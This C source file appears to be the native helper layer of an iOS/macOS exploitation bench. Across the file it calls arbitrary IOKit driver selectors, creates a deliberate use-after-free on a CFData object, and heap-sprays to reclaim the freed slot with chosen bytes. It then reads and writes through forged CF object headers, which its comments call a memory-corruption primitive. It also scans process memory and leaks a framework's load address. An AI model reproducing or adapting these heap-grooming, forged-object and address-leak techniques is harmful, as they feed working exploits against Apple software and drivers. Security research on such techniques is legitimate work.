#include <CoreFoundation/CoreFoundation.h>
// Minimal IOKit bridge: open a service by name and call one external method. The bench uses it to walk driver
// surfaces from a script instead of recompiling a probe for every selector.
#include <IOKit/IOKitLib.h>
#include <string.h>
#include <stdlib.h>

uint64_t b27_io_open(const char *name) {
    if (!name) return 0;
    CFMutableDictionaryRef matching = IOServiceMatching(name);
    if (!matching) return 0;
    io_service_t service = IOServiceGetMatchingService(kIOMainPortDefault, matching);
    if (!service) return 0;
    io_connect_t connection = 0;
    kern_return_t result = IOServiceOpen(service, mach_task_self(), 0, &connection);
    IOObjectRelease(service);
    if (result != KERN_SUCCESS) return 0;
    return (uint64_t)connection;
}

int b27_io_close(uint64_t connection) {
    if (!connection) return -1;
    return (int)IOServiceClose((io_connect_t)connection);
}

/// Calls a struct method. Returns the kern return; `outSize` is in/out.
int b27_io_call(uint64_t connection, uint32_t selector,
                const void *input, size_t inputSize,
                void *output, size_t *outputSize) {
    if (!connection) return -1;
    return (int)IOConnectCallStructMethod((io_connect_t)connection, selector,
                                          input, inputSize, output, outputSize);
}

int b27_io_call_scalar(uint64_t connection, uint32_t selector,
                       const uint64_t *input, uint32_t inputCount,
                       uint64_t *output, uint32_t *outputCount) {
    if (!connection) return -1;
    return (int)IOConnectCallScalarMethod((io_connect_t)connection, selector,
                                          input, inputCount, output, outputCount);
}

#include <mach/mach.h>
#include <malloc/malloc.h>
#include <mach/vm_region.h>


/// Returns the VM region that contains `address`, so a faulting pointer can be placed inside an allocation.
/// `mach_vm.h` is marked unsupported in the phone SDK, so the routine is declared here directly.
extern kern_return_t mach_vm_region_recurse(vm_map_t target_task,
                                            uint64_t *address,
                                            uint64_t *size,
                                            natural_t *nesting_depth,
                                            vm_region_recurse_info_t info,
                                            mach_msg_type_number_t *info_count);

int b27_vm_region(uint64_t address, uint64_t *start, uint64_t *size, int *protection) {
    uint64_t region = address;
    uint64_t region_size = 0;
    natural_t depth = 0;
    vm_region_submap_info_data_64_t info;
    mach_msg_type_number_t count = VM_REGION_SUBMAP_INFO_COUNT_64;
    kern_return_t result = mach_vm_region_recurse(mach_task_self(), &region, &region_size,
                                                  &depth, (vm_region_recurse_info_t)&info, &count);
    if (result != KERN_SUCCESS) return (int)result;
    if (start) *start = region;
    if (size) *size = region_size;
    if (protection) *protection = (int)info.protection;
    return 0;
}

/// Size of the malloc block that starts at `address`, or 0 when it is not a block start.
uint64_t b27_malloc_size(uint64_t address) {
    return (uint64_t)malloc_size((const void *)(uintptr_t)address);
}


void b27_cf_release(const void *ref) {
    if (ref) CFRelease((CFTypeRef)ref);
}


/* Self-test: create and release a CFData entirely in C, so a crash here isolates the
   bridge from Swift/ARC effects. */
int b27_cf_release_selftest(void) {
    unsigned char bytes[48];
    for (int i = 0; i < 48; i++) bytes[i] = (unsigned char)('A' + (i % 4));
    CFDataRef data = CFDataCreate(NULL, bytes, 48);
    if (!data) return -1;
    CFIndex length = CFDataGetLength(data);
    const UInt8 *base = CFDataGetBytePtr(data);
    (void)base;
    CFRelease(data);
    return (int)length;
}


/* ---- object lifecycle kept entirely in C, so ARC never drops a reference twice ---- */
static CFTypeRef g_uaf_object = NULL;
static uintptr_t g_uaf_address = 0;
static void* g_uaf_reclaim = NULL;
static size_t g_uaf_reclaim_size = 0;

uint64_t b27_uaf_create(int length) {
    if (length <= 0 || length > 4096) return 0;
    if (g_uaf_object) { CFRelease(g_uaf_object); g_uaf_object = NULL; }
    unsigned char* bytes = (unsigned char*)malloc((size_t)length);
    if (!bytes) return 0;
    for (int i = 0; i < length; i++) bytes[i] = (unsigned char)('A' + (i % 26));
    CFDataRef data = CFDataCreate(NULL, bytes, (CFIndex)length);
    free(bytes);
    if (!data) return 0;
    g_uaf_object = data;
    g_uaf_address = (uintptr_t)data;
    return (uint64_t)g_uaf_address;
}

uint64_t b27_uaf_address(void) { return (uint64_t)g_uaf_address; }

int b27_uaf_release(void) {
    if (!g_uaf_object) return -1;
    CFTypeRef object = g_uaf_object;
    g_uaf_object = NULL;             /* the recorded address stays for reuse */
    CFRelease(object);
    return 0;
}

int b27_uaf_probe(uint64_t address, int* out_length, uint64_t* out_base, uint64_t* out_isa) {
    if (!address) return -1;
    CFDataRef data = (CFDataRef)(uintptr_t)address;
    *out_isa = (uint64_t)(*(const uintptr_t*)(uintptr_t)address);
    *out_length = (int)CFDataGetLength(data);
    const UInt8* base = CFDataGetBytePtr(data);
    *out_base = (uint64_t)(uintptr_t)base;
    return 0;
}

static void* keep_blocks[256];



/* Release the tracked object, then spray same-size blocks and report which one lands on the
   freed address (0 when none did). The matching block is filled with our bytes. */
uint64_t b27_uaf_cycle_spray(const uint8_t* bytes, int count, int total, int attempts,
                             uint64_t* out_freed, int* out_index) {
    if (!g_uaf_object || count <= 0 || total <= 0 || attempts <= 0) return 0;
    uint64_t freed = (uint64_t)g_uaf_address;
    CFTypeRef object = g_uaf_object;
    g_uaf_object = NULL;
    CFRelease(object);

    uint64_t match = 0;
    int match_index = -1;
    for (int i = 0; i < attempts; i++) {
        unsigned char* buffer = (unsigned char*)malloc((size_t)total);
        if (!buffer) break;
        for (int j = 0; j < total; j++) buffer[j] = bytes[j % count];
        if ((uint64_t)(uintptr_t)buffer == freed) {
            match = freed;
            match_index = i;
            if (g_uaf_reclaim) { free(g_uaf_reclaim); g_uaf_reclaim = NULL; }
            g_uaf_reclaim = buffer;
            g_uaf_reclaim_size = (size_t)total;
            break;
        }
        /* keep the block alive so it cannot be reused by the next iteration */
        if (i < 255) keep_blocks[i] = buffer;
    }
    if (out_freed) *out_freed = freed;
    if (out_index) *out_index = match_index;
    return match;
}

uint64_t b27_uaf_reclaim(int total, const uint8_t* bytes, int count) {
    if (total <= 0 || total > 65536 || count <= 0) return 0;
    if (g_uaf_reclaim) { free(g_uaf_reclaim); g_uaf_reclaim = NULL; }
    unsigned char* buffer = (unsigned char*)malloc((size_t)total);
    if (!buffer) return 0;
    for (int i = 0; i < total; i++) buffer[i] = bytes[i % count];
    g_uaf_reclaim = buffer;
    g_uaf_reclaim_size = (size_t)total;
    return (uint64_t)(uintptr_t)buffer;
}


/* Release the tracked object and immediately allocate a same-size block filled with our
   bytes, so the freed chunk is reused before any other allocation can take it. */
uint64_t b27_uaf_cycle(const uint8_t* bytes, int count, int total, uint64_t* out_freed) {
    if (!g_uaf_object || count <= 0 || total <= 0) return 0;
    uint64_t freed = (uint64_t)g_uaf_address;
    CFTypeRef object = g_uaf_object;
    g_uaf_object = NULL;
    CFRelease(object);
    unsigned char* buffer = (unsigned char*)malloc((size_t)total);
    if (!buffer) return 0;
    for (int i = 0; i < total; i++) buffer[i] = bytes[i % count];
    if (g_uaf_reclaim) { free(g_uaf_reclaim); g_uaf_reclaim = NULL; }
    g_uaf_reclaim = buffer;
    g_uaf_reclaim_size = (size_t)total;
    if (out_freed) *out_freed = freed;
    return (uint64_t)(uintptr_t)buffer;
}


/* Several live objects at once, so the stride between their addresses reveals the size class. */
static CFTypeRef g_many[64];
static int g_many_count = 0;
static void* g_spray_list[512];

int b27_uaf_create_many(int count, int length, uint64_t* out, int max) {
    if (count <= 0 || count > 64 || length <= 0 || max <= 0) return 0;
    if (count > max) count = max;
    unsigned char* bytes = (unsigned char*)malloc((size_t)length);
    if (!bytes) return 0;
    for (int i = 0; i < length; i++) bytes[i] = (unsigned char)('A' + (i % 26));
    int made = 0;
    for (int i = 0; i < count; i++) {
        CFDataRef data = CFDataCreate(NULL, bytes, (CFIndex)length);
        if (!data) break;
        g_many[i] = data;
        out[i] = (uint64_t)(uintptr_t)data;
        made++;
    }
    free(bytes);
    g_many_count = made;
    return made;
}

void b27_uaf_free_many(void) {
    for (int i = 0; i < g_many_count; i++) {
        if (g_many[i]) { CFRelease(g_many[i]); g_many[i] = NULL; }
    }
    g_many_count = 0;
}

int b27_uaf_spray_list(int total, int attempts, uint64_t* out, int max) {
    if (total <= 0 || attempts <= 0 || max <= 0) return 0;
    if (attempts > max) attempts = max;
    if (attempts > 512) attempts = 512;
    int made = 0;
    for (int i = 0; i < attempts; i++) {
        void* buffer = malloc((size_t)total);
        if (!buffer) break;
        for (int j = 0; j < total; j++) ((unsigned char*)buffer)[j] = (unsigned char)('a' + (j % 26));
        g_spray_list[i] = buffer;
        out[i] = (uint64_t)(uintptr_t)buffer;
        made++;
    }
    return made;
}

void b27_uaf_spray_release(void) {
    for (int i = 0; i < 512; i++) {
        if (g_spray_list[i]) { free(g_spray_list[i]); g_spray_list[i] = NULL; }
    }
}


/* Same spray, but each block is filled with caller-provided bytes so a reclaimed slot looks
   like the object we want. */
int b27_uaf_spray_fill(int total, int attempts, const uint8_t* bytes, int count,
                       uint64_t* out, int max) {
    if (total <= 0 || attempts <= 0 || count <= 0 || max <= 0) return 0;
    if (attempts > max) attempts = max;
    if (attempts > 512) attempts = 512;
    int made = 0;
    for (int i = 0; i < attempts; i++) {
        unsigned char* buffer = (unsigned char*)malloc((size_t)total);
        if (!buffer) break;
        for (int j = 0; j < total; j++) buffer[j] = bytes[j % count];
        g_spray_list[i] = buffer;
        out[i] = (uint64_t)(uintptr_t)buffer;
        made++;
    }
    return made;
}


/* Free the live objects and immediately fill the freed slots with our bytes, all inside one
   C call so no Swift allocation can take the chunks in between. */
int b27_uaf_free_and_fill(int total, int attempts, const uint8_t* bytes, int count,
                          uint64_t* out, int max) {
    b27_uaf_free_many();
    return b27_uaf_spray_fill(total, attempts, bytes, count, out, max);
}


/* Treat an address as a CFMutableData and call CFDataReplaceBytes on it. With a forged header
   whose bytes pointer and capacity are ours, this is the write half of the primitive. */
int b27_uaf_replace(uint64_t address, int offset, const uint8_t* payload, int count) {
    if (!address || count <= 0) return -1;
    CFMutableDataRef data = (CFMutableDataRef)(uintptr_t)address;
    CFDataReplaceBytes(data, CFRangeMake((CFIndex)offset, (CFIndex)count),
                       payload, (CFIndex)count);
    return 0;
}

/* Read through a forged CFData: proves the fake object is a working CF object. */
int b27_uaf_read(uint64_t address, int offset, uint8_t* out, int count) {
    if (!address || count <= 0) return -1;
    CFDataRef data = (CFDataRef)(uintptr_t)address;
    CFDataGetBytes(data, CFRangeMake((CFIndex)offset, (CFIndex)count), out);
    return 0;
}


int b27_cf_retain_count(uint64_t address) {
    if (!address) return -1;
    return (int)CFGetRetainCount((CFTypeRef)(uintptr_t)address);
}

/* Zero a small field inside an object, so the effect of each header field on the retain count
   can be measured before the document write replaces this helper. */
int b27_cf_zero_field(uint64_t address, int offset, int size) {
    if (!address || offset < 0 || size <= 0 || size > 8) return -1;
    volatile unsigned char* field = (volatile unsigned char*)(uintptr_t)(address + (uint64_t)offset);
    for (int i = 0; i < size; i++) field[i] = 0;
    return 0;
}


/* Free a single object from the many-list, leaving its neighbours alive so the chunk cannot
   coalesce, then fill freed slots immediately. */
static uintptr_t g_last_freed_one = 0;

uint64_t b27_uaf_free_one(int index) {
    if (index < 0 || index >= g_many_count) return 0;
    if (!g_many[index]) return 0;
    uintptr_t address = (uintptr_t)g_many[index];
    CFTypeRef object = g_many[index];
    g_many[index] = NULL;
    CFRelease(object);
    g_last_freed_one = address;
    return (uint64_t)address;
}

uint64_t b27_uaf_fill_after_one(int total, int attempts, const uint8_t* bytes, int count,
                                uint64_t* out, int max) {
    int made = b27_uaf_spray_fill(total, attempts, bytes, count, out, max);
    (void)made;
    return (uint64_t)g_last_freed_one;
}


#include <string.h>
#include <stdio.h>

static int b27_scan_region(const uint8_t *marker, int marker_len, uint64_t start, uint64_t size, char *out, int outlen) {
    int hits = 0;
    int used = 0;
    for (uint64_t offset = 0; offset + (uint64_t)marker_len <= size; offset++) {
        if (memcmp((const void *)(start + offset), marker, (size_t)marker_len) == 0) {
            int written = snprintf(out + used, (size_t)(outlen - used), "%s%llx",
                                   used > 0 ? "," : "", (unsigned long long)(start + offset));
            if (written <= 0 || used + written >= outlen - 1) {
                break;
            }
            used += written;
            hits++;
            if (hits >= 64) {
                break;
            }
        }
    }
    return hits;
}

const char *b27_mem_scan(const uint8_t *marker, int marker_len, uint64_t start, uint64_t max_size) {
    static char result[4000];
    result[0] = 0;
    if (marker_len <= 0 || marker_len > 32) {
        return "bad-marker";
    }
    uint64_t address = start;
    uint64_t end = start + max_size;
    int total = 0;
    while (address < end && total < 64) {
        mach_vm_size_t region_size = 0;
        mach_vm_address_t region_address = address;
        natural_t depth = 0;
        vm_region_submap_info_data_64_t info;
        mach_msg_type_number_t count = VM_REGION_SUBMAP_INFO_COUNT_64;
        kern_return_t status = mach_vm_region_recurse(mach_task_self(), &region_address, &region_size,
                                                     &depth, (vm_region_recurse_info_t)&info, &count);
        if (status != KERN_SUCCESS) {
            break;
        }
        if (region_address + region_size > end) {
            region_size = end - region_address;
        }
        if (region_address < start) {
            uint64_t adjust = start - region_address;
            if (adjust >= region_size) {
                break;
            }
            region_address += adjust;
            region_size -= adjust;
        }
        if ((info.protection & VM_PROT_READ) && region_size > (mach_vm_size_t)marker_len) {
            char part[1024];
            part[0] = 0;
            int hits = b27_scan_region(marker, marker_len, (uint64_t)region_address, (uint64_t)region_size, part, sizeof part);
            if (hits > 0) {
                if (total > 0) {
                    strncat(result, ";", sizeof result - strlen(result) - 1);
                }
                strncat(result, part, sizeof result - strlen(result) - 1);
                total += hits;
            }
        }
        uint64_t next = (uint64_t)region_address + (uint64_t)region_size;
        if (next <= address) {
            break;
        }
        address = next;
    }
    if (total == 0) {
        return "none";
    }
    return result;
}


#include <dlfcn.h>

uint64_t b27_dladdr_base(const char *symbol) {
    if (symbol == NULL) {
        return 0;
    }
    void *handle = dlopen("/System/Library/Frameworks/CoreGraphics.framework/CoreGraphics", RTLD_NOW);
    if (handle == NULL) {
        handle = dlopen(NULL, RTLD_NOW);
    }
    if (handle == NULL) {
        return 0;
    }
    void *pointer = dlsym(handle, symbol);
    if (pointer == NULL) {
        return 0;
    }
    Dl_info info;
    if (dladdr(pointer, &info) == 0) {
        return 0;
    }
    return (uint64_t)info.dli_fbase;
}


const char *b27_mem_find(const uint8_t *marker, int marker_len, uint64_t start, uint64_t max_size) {
    static char found[8000];
    found[0] = 0;
    if (marker_len <= 0 || marker_len > 32) {
        return "bad-marker";
    }
    uint64_t address = start;
    uint64_t end = start + max_size;
    int total = 0;
    while (address < end && total < 6) {
        mach_vm_size_t region_size = 0;
        mach_vm_address_t region_address = address;
        natural_t depth = 0;
        vm_region_submap_info_data_64_t info;
        mach_msg_type_number_t count = VM_REGION_SUBMAP_INFO_COUNT_64;
        kern_return_t status = mach_vm_region_recurse(mach_task_self(), &region_address, &region_size,
                                                     &depth, (vm_region_recurse_info_t)&info, &count);
        if (status != KERN_SUCCESS) {
            break;
        }
        if (region_address + region_size > end) {
            region_size = end - region_address;
        }
        if (region_address < start) {
            uint64_t adjust = start - region_address;
            if (adjust >= region_size) {
                break;
            }
            region_address += adjust;
            region_size -= adjust;
        }
        if ((info.protection & VM_PROT_READ) && region_size > (mach_vm_size_t)marker_len) {
            const uint8_t *scan = (const uint8_t *)region_address;
            uint64_t limit = region_size - (uint64_t)marker_len;
            for (uint64_t offset = 0; offset <= limit && total < 6; offset++) {
                if (memcmp(scan + offset, marker, (size_t)marker_len) == 0) {
                    int written = snprintf(found + strlen(found), sizeof found - strlen(found),
                                           "%s%llx", total > 0 ? ";" : "",
                                           (unsigned long long)(region_address + offset));
                    if (written <= 0) {
                        break;
                    }
                    uint64_t base = (offset >= 0x40) ? (offset - 0x40) : 0;
                    for (int word = 0; word < 16; word++) {
                        uint64_t candidate = base + (uint64_t)word * 8;
                        uint64_t value = 0;
                        if (candidate + 8 <= region_size) {
                            memcpy(&value, scan + candidate, 8);
                        }
                        snprintf(found + strlen(found), sizeof found - strlen(found), ":%016llx",
                                 (unsigned long long)value);
                    }
                    if (strlen(found) >= sizeof found - 200) {
                        break;
                    }
                    total++;
                }
            }
        }
        uint64_t next = (uint64_t)region_address + (uint64_t)region_size;
        if (next <= address) {
            break;
        }
        address = next;
    }
    if (total == 0) {
        return "none";
    }
    return found;
}
